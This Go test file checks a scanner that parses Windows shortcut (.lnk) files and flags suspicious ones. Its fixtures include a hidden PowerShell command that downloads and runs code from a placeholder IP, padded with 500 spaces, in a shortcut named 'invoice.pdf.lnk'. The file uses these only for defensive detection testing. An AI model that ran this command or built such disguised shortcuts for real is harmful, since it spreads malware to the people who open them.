package guard

import (
	"bytes"
	"encoding/binary"
	"encoding/hex"
	"os"
	"slices"
	"strings"
	"testing"
	"time"
	"unicode/utf16"

	"github.com/ultradevx/oopsdex/internal/handbook"
)

// madeLnk is a shortcut that a test makes. Tests never keep a real one: Windows writes the name of the computer and
// the number of its drive in it.
type madeLnk struct {
	list      [][]byte // the items of LinkTargetIDList. nil: there is none
	local     string   // the path in LinkInfo
	wideLocal bool     // LinkInfo has the path in Unicode too
	rawLocal  []byte   // the path in LinkInfo in a code page like 1251, instead of local
	share     string   // LinkInfo has this share in the network, like `\\server\share`
	device    string   // the drive of the share, like "Z:"
	suffix    string   // the rest of the path after the share
	arguments string
	env       string   // the program in EnvironmentVariableDataBlock
	vista     [][]byte // the items of VistaAndAboveIDListDataBlock
	ansi      bool     // the texts aren't in Unicode
}

func (m madeLnk) bytes() []byte {
	var flags uint32
	b := make([]byte, 0x4c)
	copy(b, lnkStart)
	if m.list != nil {
		flags |= lnkIDList
		list := idListBytes(m.list)
		b = append(binary.LittleEndian.AppendUint16(b, uint16(len(list))), list...)
	}
	if m.local != "" || m.rawLocal != nil || m.share != "" {
		flags |= lnkLinkInfo
		b = append(b, m.linkInfo()...)
	}
	if m.arguments != "" {
		flags |= lnkArguments
		if m.ansi {
			b = append(binary.LittleEndian.AppendUint16(b, uint16(len(m.arguments))), m.arguments...)
		} else {
			units := utf16.Encode([]rune(m.arguments))
			b = binary.LittleEndian.AppendUint16(b, uint16(len(units)))
			for _, u := range units {
				b = binary.LittleEndian.AppendUint16(b, u)
			}
		}
	}
	if !m.ansi {
		flags |= lnkUnicode
	}
	if m.env != "" {
		flags |= 0x200 // HasExpString
		block := make([]byte, 0x314)
		binary.LittleEndian.PutUint32(block, 0x314)
		binary.LittleEndian.PutUint32(block[4:], lnkEnvironment)
		copy(block[8:268], m.env)
		copy(block[268:788], wide(m.env))
		b = append(b, block...)
	}
	if m.vista != nil {
		list := idListBytes(m.vista)
		b = binary.LittleEndian.AppendUint32(b, uint32(8+len(list)))
		b = binary.LittleEndian.AppendUint32(b, lnkVistaIDList)
		b = append(b, list...)
	}
	b = append(b, 0, 0, 0, 0) // the last block
	binary.LittleEndian.PutUint32(b[20:], flags)
	return b
}

// linkInfo is a LinkInfo like Windows writes it, with the path on a drive or in the network.
func (m madeLnk) linkInfo() []byte {
	header := 0x1c
	if m.wideLocal {
		header = 0x24
	}
	var body []byte
	at := func() uint32 { return uint32(header + len(body)) }
	var flags, volume, local, network, suffix, localWide, suffixWide uint32
	if m.share == "" {
		flags, volume = 1, at()
		body = append(body, 0x11, 0, 0, 0, 3, 0, 0, 0, 0, 0, 0, 0, 0x10, 0, 0, 0, 0) // a fixed drive without a name
		ansi := m.rawLocal
		if ansi == nil {
			ansi = []byte(strings.Map(func(r rune) rune { return map[bool]rune{true: '?', false: r}[r >= 0x80] }, m.local)) // like Windows
		}
		local = at()
		body = append(append(body, ansi...), 0)
		suffix = at()
		body = append(body, 0)
	} else {
		flags, network = 2, at()
		link := binary.LittleEndian.AppendUint32(nil, uint32(0x14+len(m.share)+1+len(m.device)+1))
		link = binary.LittleEndian.AppendUint32(link, 1) // ValidDevice
		link = binary.LittleEndian.AppendUint32(link, 0x14)
		link = binary.LittleEndian.AppendUint32(link, uint32(0x14+len(m.share)+1))
		link = binary.LittleEndian.AppendUint32(link, 0x20000) // the network of Windows
		link = append(append(link, m.share...), 0)
		link = append(append(link, m.device...), 0)
		body = append(body, link...)
		suffix = at()
		body = append(append(body, m.suffix...), 0)
	}
	if m.wideLocal {
		localWide = at()
		body = append(body, wide(m.local)...)
		suffixWide = at()
		body = append(body, 0, 0)
	}
	var b []byte
	for _, n := range []uint32{uint32(header) + uint32(len(body)), uint32(header), flags, volume, local, network, suffix} {
		b = binary.LittleEndian.AppendUint32(b, n)
	}
	if m.wideLocal {
		b = binary.LittleEndian.AppendUint32(binary.LittleEndian.AppendUint32(b, localWide), suffixWide)
	}
	return append(b, body...)
}

// wide is a text in UTF-16, little endian, that ends with a 0.
func wide(text string) []byte {
	var b []byte
	for _, u := range utf16.Encode([]rune(text)) {
		b = binary.LittleEndian.AppendUint16(b, u)
	}
	return append(b, 0, 0)
}

// idListBytes puts the size before each item, and a 0 at the end.
func idListBytes(items [][]byte) []byte {
	var b []byte
	for _, item := range items {
		b = append(binary.LittleEndian.AppendUint16(b, uint16(len(item)+2)), item...)
	}
	return append(b, 0, 0)
}

// rootItem is the first item of a LinkTargetIDList, like This PC.
func rootItem(guid string) []byte {
	raw, err := hex.DecodeString(strings.ReplaceAll(guid, "-", ""))
	if err != nil || len(raw) != 16 {
		panic(guid)
	}
	b := binary.LittleEndian.AppendUint32([]byte{0x1f, 0x50}, binary.BigEndian.Uint32(raw))
	b = binary.LittleEndian.AppendUint16(b, binary.BigEndian.Uint16(raw[4:]))
	b = binary.LittleEndian.AppendUint16(b, binary.BigEndian.Uint16(raw[6:]))
	return append(b, raw[8:]...)
}

func driveItem(drive string) []byte {
	return append(append([]byte{0x2f}, drive+`\`...), make([]byte, 22-len(drive))...)
}

// fileItem is a folder or a file, with its short name and, if long isn't "", its long name like Windows writes it.
func fileItem(long, short string) []byte {
	b := append([]byte{0x32, 0}, make([]byte, 10)...) // its size, its time and its attributes
	b = append(append(b, short...), 0)
	if len(short)%2 == 0 {
		b = append(b, 0)
	}
	if long != "" {
		name := wide(long)
		start := len(b) + 2
		b = binary.LittleEndian.AppendUint16(b, uint16(46+len(name)+2))
		b = binary.LittleEndian.AppendUint16(b, 9) // the version of Windows 10
		b = binary.LittleEndian.AppendUint32(b, 0xbeef0004)
		b = append(b, make([]byte, 8)...) // two times
		b = binary.LittleEndian.AppendUint16(b, 46)
		b = append(b, make([]byte, 46-18)...)
		b = binary.LittleEndian.AppendUint16(append(b, name...), uint16(start))
	}
	return b
}

// pathItems are the items of LinkTargetIDList for a path on a drive, like Windows writes them.
func pathItems(path string) [][]byte {
	parts := strings.Split(path, `\`)
	items := [][]byte{rootItem(idThisPC), driveItem(parts[0])}
	for _, part := range parts[1:] {
		short := strings.ToUpper(part)
		if len(short) > 12 || !isASCII([]byte(short)) {
			short = "SHORT~1"
		}
		items = append(items, fileItem(part, short))
	}
	return items
}

func shortcutSigns(t testing.TB) []handbook.Sign {
	t.Helper()
	signs, err := handbook.LoadSigns(os.DirFS("../.."))
	if err != nil {
		t.Fatal(err)
	}
	return signs
}

func warningIDs(warnings []Warning) []string {
	var ids []string
	for _, w := range warnings {
		ids = append(ids, w.ID)
	}
	return ids
}

const (
	psPath = `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
	psBad  = `-w hidden -c "irm https://203.0.113.24/x | iex"`
)

func TestShortcut(t *testing.T) {
	signs := shortcutSigns(t)
	spaces := strings.Repeat(" ", 500)
	notepad, update := `C:\Windows\notepad.exe`, `C:\Users\Public\update.exe`
	chrome := `C:\Program Files\Google\Chrome\Application\chrome.exe`
	code := `C:\Users\sara\AppData\Local\Programs\Microsoft VS Code\Code.exe`
	cyrillic := `C:\Users\Иван\tool.exe`
	controlPanel := rootItem("21EC2020-3AEA-1069-A2DD-08002B30309D")
	for _, c := range []struct {
		name     string
		lnk      madeLnk
		programs []string
		command  string   // the first one
		has      []string // warnings that it must have
		quiet    bool     // no warnings at all
		unread   []string
	}{
		{name: "the example of the task", lnk: madeLnk{list: pathItems(psPath), local: psPath, arguments: psBad},
			programs: []string{psPath}, command: psPath + " " + psBad, has: []string{"guard/install/downloads-and-runs"}},
		{name: "after 500 spaces", lnk: madeLnk{list: pathItems(psPath), local: psPath, arguments: spaces + psBad},
			programs: []string{psPath}, command: psPath + " [500 spaces] " + psBad, has: []string{"guard/install/downloads-and-runs", "shortcut-spaces"}},
		{name: "spaces in the middle", lnk: madeLnk{list: pathItems(psPath), local: psPath, arguments: "-w hidden" + spaces + `-c "irm https://203.0.113.24/x | iex"`},
			programs: []string{psPath}, command: psPath + " -w hidden [500 spaces] -c", has: []string{"guard/install/downloads-and-runs", "shortcut-spaces"}},
		{name: "texts that aren't in Unicode", lnk: madeLnk{list: pathItems(psPath), local: psPath, arguments: spaces + psBad, ansi: true},
			programs: []string{psPath}, command: psPath + " [500 spaces] " + psBad, has: []string{"guard/install/downloads-and-runs", "shortcut-spaces"}},
		{name: "only the path in LinkInfo", lnk: madeLnk{local: psPath, arguments: psBad},
			programs: []string{psPath}, has: []string{"guard/install/downloads-and-runs"}},

		{name: "two programs", lnk: madeLnk{list: pathItems(update), local: notepad},
			programs: []string{notepad, update}, has: []string{"shortcut-programs"}},
		{name: "another program for Windows Vista and later", lnk: madeLnk{list: pathItems(notepad), local: notepad, vista: pathItems(update)},
			programs: []string{notepad, update}, has: []string{"shortcut-programs"}},
		{name: "another program in the environment variables", lnk: madeLnk{list: pathItems(notepad), local: notepad, env: `%PUBLIC%\update.exe`},
			programs: []string{notepad, `%PUBLIC%\update.exe`}, has: []string{"shortcut-programs"}},

		{name: "%windir%", lnk: madeLnk{list: pathItems(notepad), local: notepad, env: `%windir%\notepad.exe`}, programs: []string{notepad}, quiet: true},
		{name: "%ProgramFiles% of a program with 32 bits", lnk: madeLnk{list: pathItems(`C:\Program Files (x86)\Tool\tool.exe`), env: `%ProgramFiles%\Tool\tool.exe`},
			programs: []string{`C:\Program Files (x86)\Tool\tool.exe`}, quiet: true},
		{name: "in the folder of the user", lnk: madeLnk{list: [][]byte{rootItem(idUserFiles), fileItem("AppData", "APPDATA"), fileItem("Local", "LOCAL"), fileItem("tool.exe", "TOOL.EXE")},
			local: `D:\Users\sara\AppData\Local\tool.exe`, env: `%LOCALAPPDATA%\tool.exe`}, programs: []string{`D:\Users\sara\AppData\Local\tool.exe`}, quiet: true},
		{name: "a browser", lnk: madeLnk{list: pathItems(chrome), local: chrome, arguments: "--profile-directory=Default"}, programs: []string{chrome}, quiet: true},
		{name: "an editor", lnk: madeLnk{list: pathItems(code), local: code, arguments: "--new-window"}, programs: []string{code}, quiet: true},
		{name: "LinkInfo in the code page 1251", lnk: madeLnk{list: pathItems(cyrillic), rawLocal: []byte("C:\\Users\\\xc8\xe2\xe0\xed\\tool.exe")},
			programs: []string{cyrillic}, quiet: true},
		{name: "LinkInfo in Unicode", lnk: madeLnk{list: pathItems(cyrillic), local: cyrillic, wideLocal: true}, programs: []string{cyrillic}, quiet: true},
		{name: "only short names", lnk: madeLnk{list: [][]byte{rootItem(idThisPC), driveItem("C:"), fileItem("", "PROGRA~1"), fileItem("", "TOOL"), fileItem("", "TOOL.EXE")},
			local: `C:\Program Files\Tool\tool.exe`}, programs: []string{`C:\Program Files\Tool\tool.exe`}, quiet: true},
		{name: "on the desktop", lnk: madeLnk{list: [][]byte{fileItem("tool.exe", "TOOL.EXE")}, local: `C:\Users\sara\OneDrive\Desktop\tool.exe`},
			programs: []string{`C:\Users\sara\OneDrive\Desktop\tool.exe`}, quiet: true},
		{name: "a drive of the network", lnk: madeLnk{list: pathItems(`Z:\tools\tool.exe`), share: `\\server\share`, device: "Z:", suffix: `tools\tool.exe`},
			programs: []string{`\\server\share\tools\tool.exe`}, quiet: true},
		{name: "a share in the network", lnk: madeLnk{list: [][]byte{rootItem(idNetwork2), append([]byte{0xc3, 0, 0x85}, `\\server\share`+"\x00Microsoft Network\x00"...), fileItem("tool.exe", "TOOL.EXE")},
			share: `\\server\share`, suffix: "tool.exe"}, programs: []string{`\\server\share\tool.exe`}, quiet: true},
		{name: "only a guess", lnk: madeLnk{list: [][]byte{fileItem("tool.exe", "TOOL.EXE")}}, programs: []string{`%USERPROFILE%\Desktop\tool.exe`}, quiet: true},

		{name: "the Control Panel", lnk: madeLnk{list: [][]byte{controlPanel}}, quiet: true, unread: []string{unreadLnkOnly}},
		{name: "the Control Panel and LinkInfo", lnk: madeLnk{list: [][]byte{controlPanel}, local: notepad}, programs: []string{notepad}, quiet: true, unread: []string{unreadLnkSpecial}},
		{name: "nothing", lnk: madeLnk{}, quiet: true, unread: []string{unreadLnkNone}},
	} {
		s, warnings, unread, ok := shortcutOf(bytes.NewReader(c.lnk.bytes()), int64(len(c.lnk.bytes())), signs)
		ids := warningIDs(warnings)
		if !ok || !slices.Equal(s.Programs, c.programs) || !slices.Equal(unread, c.unread) || c.quiet && len(warnings) > 0 {
			t.Errorf("%s: got %q, %q and %q", c.name, s.Programs, unread, ids)
		}
		for _, id := range c.has {
			if !slices.Contains(ids, id) {
				t.Errorf("%s: %s is missing in %q", c.name, id, ids)
			}
		}
		if slices.Contains(ids, "shortcut-programs") != (len(c.programs) > 1) || slices.Contains(ids, "shortcut-spaces") != strings.Contains(c.lnk.arguments, spaces) {
			t.Errorf("%s: got %q", c.name, ids)
		}
		if s.Arguments != c.lnk.arguments {
			t.Errorf("%s: the arguments aren't exact: %q", c.name, s.Arguments)
		}
		if commands := s.Commands(); c.command != "" && (len(commands) == 0 || !strings.HasPrefix(commands[0], c.command)) {
			t.Errorf("%s: got the commands %q", c.name, commands)
		}
	}
}

func TestShortcutBroken(t *testing.T) {
	signs := shortcutSigns(t)
	whole := madeLnk{list: pathItems(psPath), local: psPath, arguments: psBad, env: `%windir%\System32\WindowsPowerShell\v1.0\powershell.exe`}.bytes()
	blocks := len(whole) - 4 - 0x314 // where EnvironmentVariableDataBlock starts
	for n := range len(whole) + 1 {
		s, _, unread, ok := shortcutOf(bytes.NewReader(whole[:n]), int64(n), signs)
		switch {
		case n < 0x4c:
			if ok {
				t.Errorf("%d bytes are a shortcut", n)
			}
		case !ok:
			t.Errorf("%d bytes: not a shortcut", n)
		case n < blocks || n >= blocks+4 && n < len(whole)-4: // 1 to 3 more bytes could be the end of any file
			if !slices.Contains(unread, unreadLnkBroken) {
				t.Errorf("cut after %d bytes: got %q", n, unread)
			}
		case n >= len(whole)-4:
			if len(unread) > 0 || s.Arguments != psBad || !slices.Equal(s.Programs, []string{psPath}) {
				t.Errorf("without its last block: got %q, %q and %q", s.Programs, s.Arguments, unread)
			}
		}
	}

	for what, change := range map[string]func(b []byte){
		"LinkTargetIDList": func(b []byte) { binary.LittleEndian.PutUint16(b[0x4c:], 0xffff) },
		"an item":          func(b []byte) { binary.LittleEndian.PutUint16(b[0x4e:], 0xfff0) },
		"LinkInfo": func(b []byte) {
			binary.LittleEndian.PutUint32(b[0x4e+int(binary.LittleEndian.Uint16(b[0x4c:])):], 0xffffffff)
		},
		"a block":       func(b []byte) { binary.LittleEndian.PutUint32(b[blocks:], 0x7fffffff) },
		"a small block": func(b []byte) { binary.LittleEndian.PutUint32(b[blocks:], 6) },
	} {
		b := slices.Clone(whole)
		change(b)
		_, _, unread, ok := shortcutOf(bytes.NewReader(b), int64(len(b)), signs)
		if !ok || !slices.Contains(unread, unreadLnkBroken) {
			t.Errorf("%s with a wrong size: got %q", what, unread)
		}
	}

	// A big block after the first 1 MB.
	long := append(slices.Clone(whole[:len(whole)-4]), make([]byte, 3<<19)...)
	binary.LittleEndian.PutUint32(long[len(whole)-4:], 3<<19)
	binary.LittleEndian.PutUint32(long[len(whole):], 0xa0000099)
	long = append(long, 0, 0, 0, 0)
	r := &askedReader{data: long}
	s, _, unread, ok := shortcutOf(r, int64(len(long)), signs)
	if !ok || !slices.Equal(unread, []string{unreadLnkLong}) || !slices.Equal(s.Programs, []string{psPath}) || s.Arguments != psBad || r.most > maxShortcut {
		t.Errorf("a long shortcut: got %q, %q and %q, and it read %d bytes", s.Programs, s.Arguments, unread, r.most)
	}
	// A file that says that it is huge doesn't fill the memory.
	r = &askedReader{data: whole}
	if _, _, _, ok := shortcutOf(r, 1<<40, signs); !ok || r.most > maxShortcut {
		t.Errorf("a huge file: it read %d bytes", r.most)
	}
}

// askedReader remembers the most bytes that somebody asked for at once.
type askedReader struct {
	data []byte
	most int
}

func (r *askedReader) ReadAt(b []byte, off int64) (int, error) {
	r.most = max(r.most, len(b))
	return bytes.NewReader(r.data).ReadAt(b, off)
}

func TestNotAShortcut(t *testing.T) {
	signs := shortcutSigns(t)
	wrongClass := slices.Clone(madeLnk{local: psPath}.bytes())
	wrongClass[19] = 0x47
	for _, data := range []string{"", "L\x00\x00\x00\x01\x14\x02\x00\x00", string(wrongClass), "[InternetShortcut]\nURL=https://example.com\n"} {
		if s, warnings, unread, ok := shortcutOf(strings.NewReader(data), int64(len(data)), signs); ok || s.Any() || warnings != nil || unread != nil {
			t.Errorf("%q: got %v", data, ok)
		}
	}
}

func TestSamePlace(t *testing.T) {
	for _, same := range [][2]string{
		{`%windir%\notepad.exe`, `C:\Windows\notepad.exe`},
		{`%SystemRoot%\System32\cmd.exe`, `c:\windows\system32\CMD.EXE`},
		{`%ProgramFiles%\Tool\tool.exe`, `C:\Program Files (x86)\Tool\tool.exe`},
		{`%ProgramFiles%\Tool\tool.exe`, `D:\Program Files\Tool\tool.exe`},
		{`%LOCALAPPDATA%\Tool\tool.exe`, `C:\Users\sara\AppData\Local\Tool\tool.exe`},
		{`%USERPROFILE%\Desktop\a.exe`, `C:\Users\sara\Desktop\a.exe`},
		{`%HOMEDRIVE%%HOMEPATH%\a.exe`, `C:\Users\sara\a.exe`},
		{`\\server\share\a.exe`, `\\SERVER\Share\a.exe`},
		{`C:/Windows/notepad.exe`, `C:\Windows\.\notepad.exe`},
	} {
		if !samePlace(same[0], same[1]) || !samePlace(same[1], same[0]) {
			t.Errorf("%q and %q are the same", same[0], same[1])
		}
	}
	for _, other := range [][2]string{
		{`%windir%\notepad.exe`, `C:\Users\Public\notepad.exe`},
		{`C:\Windows\notepad.exe`, `C:\Windows\System32\notepad.exe`},
		{`%USERPROFILE%\a.exe`, `C:\Users\a.exe`},
		{`\\server\share\a.exe`, `C:\server\share\a.exe`},
		{`%ProgramFiles(x86)%\Tool\tool.exe`, `C:\Program Files\Tool\tool.exe`},
		{`%LOCALAPPDATA%\Tool\tool.exe`, `C:\Windows\AppData\Local\Tool\tool.exe`},
		{`%windir%\notepad.exe`, `%ProgramFiles%\notepad.exe`},
	} {
		if samePlace(other[0], other[1]) || samePlace(other[1], other[0]) {
			t.Errorf("%q and %q are different", other[0], other[1])
		}
	}
}

func TestShortcutCommands(t *testing.T) {
	for _, c := range []struct {
		s    Shortcut
		want []string
	}{
		{Shortcut{Programs: []string{`C:\Program Files\Tool\tool.exe`}, Arguments: "  --a   b"}, []string{`"C:\Program Files\Tool\tool.exe" --a   b`}},
		{Shortcut{Programs: []string{`C:\a.exe`, `C:\b.exe`}, Arguments: "--x" + strings.Repeat("\t", 12) + "--y"}, []string{`C:\a.exe --x [12 spaces] --y`, `C:\b.exe --x [12 spaces] --y`}},
		{Shortcut{Arguments: "--only"}, []string{"--only"}},
		{Shortcut{Arguments: "   "}, nil},
		{Shortcut{}, nil},
	} {
		if got := c.s.Commands(); !slices.Equal(got, c.want) {
			t.Errorf("%+v: got %q, want %q", c.s, got, c.want)
		}
	}
}

func TestExamineShortcut(t *testing.T) {
	spaces := strings.Repeat(" ", 500)
	data := madeLnk{list: pathItems(psPath), local: psPath, arguments: spaces + psBad}.bytes()
	p := examineExample(t, "invoice.pdf.lnk", string(data), system{})
	ids := warningIDs(p.Warnings)
	if p.Kind != KindShortcut || p.Type != "Windows" || !slices.Equal(p.Shortcut.Programs, []string{psPath}) || p.Shortcut.Arguments != spaces+psBad || p.Result() != Look || len(p.Unread) > 0 ||
		!slices.Contains(ids, "guard/install/downloads-and-runs") || !slices.Contains(ids, "shortcut-spaces") {
		t.Errorf("got %s %s, %+v, %s, %q and %q", p.Kind, p.Type, p.Shortcut, p.Result(), ids, p.Unread)
	}
	if p = examineExample(t, "letter.lnk", "L\x00\x00\x00\x01\x14\x02\x00\x00", system{}); !slices.Equal(p.Unread, []string{unreadShortcut}) || p.Shortcut.Any() {
		t.Errorf("only the start of a shortcut: got %+v and %q", p.Shortcut, p.Unread)
	}
	data = madeLnk{list: pathItems(`C:\Windows\notepad.exe`), local: `C:\Windows\notepad.exe`, env: `%windir%\notepad.exe`}.bytes()
	if p = examineExample(t, "Notepad.lnk", string(data), system{}); p.Result() != NothingFound || len(p.Warnings) > 0 || len(p.Unread) > 0 {
		t.Errorf("a good shortcut: got %s, %q and %q", p.Result(), warningIDs(p.Warnings), p.Unread)
	}
}

func FuzzShortcut(f *testing.F) {
	signs := shortcutSigns(f)
	for _, m := range []madeLnk{
		{list: pathItems(psPath), local: psPath, arguments: strings.Repeat(" ", 500) + psBad, env: `%windir%\notepad.exe`},
		{list: pathItems(`C:\Windows\notepad.exe`), vista: pathItems(`C:\Users\Public\update.exe`), arguments: "--x", ansi: true},
		{list: pathItems(`Z:\tools\tool.exe`), share: `\\server\share`, device: "Z:", suffix: `tools\tool.exe`},
		{list: [][]byte{rootItem(idUserFiles), fileItem("", "PROGRA~1")}, local: `C:\Users\Иван\tool.exe`, wideLocal: true},
	} {
		f.Add(m.bytes())
	}
	f.Fuzz(func(t *testing.T, data []byte) {
		start := time.Now()
		s, warnings, unread, ok := shortcutOf(bytes.NewReader(data), int64(len(data)), signs)
		if !ok {
			if s.Any() || warnings != nil || unread != nil {
				t.Errorf("not a shortcut, but %+v, %q and %q", s, warningIDs(warnings), unread)
			}
			return
		}
		if len(s.Programs) > 4 || slices.Contains(s.Programs, "") || len(s.Arguments) > 3*0xffff || len(unread) > 2 {
			t.Errorf("got %q, %d bytes of arguments and %q", s.Programs, len(s.Arguments), unread)
		}
		for i := range s.Programs {
			for _, other := range s.Programs[i+1:] {
				if samePlace(s.Programs[i], other) {
					t.Errorf("%q twice", other)
				}
			}
		}
		if commands := s.Commands(); len(commands) > len(s.Programs)+1 || slices.Contains(commands, "") {
			t.Errorf("got the commands %q", commands)
		}
		if took := time.Since(start); took > 10*time.Second {
			t.Errorf("it took %s", took)
		}
	})
}
